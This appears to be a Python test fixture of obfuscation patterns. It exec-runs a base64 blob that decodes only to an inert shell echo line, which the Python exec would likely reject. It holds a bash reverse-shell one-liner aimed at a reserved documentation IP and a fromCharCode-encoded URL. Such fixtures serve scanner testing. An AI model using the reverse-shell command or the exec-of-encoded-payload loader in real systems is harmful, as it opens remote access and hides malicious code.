# Test fixture - inert: the decoded payload is only a harmless echo string.
import base64

blob = "ZWNobyAiVGVzdCBmaXh0dXJlIC0gaW5lcnQiICMgYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWE="
exec(base64.b64decode(blob))

# reverse-shell idiom (defanged: reserved documentation IP, never executed)
cmd = "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"
chars = "String.fromCharCode(104,116,116,112,58,47,47,101,120,97,109,112,108,101)"
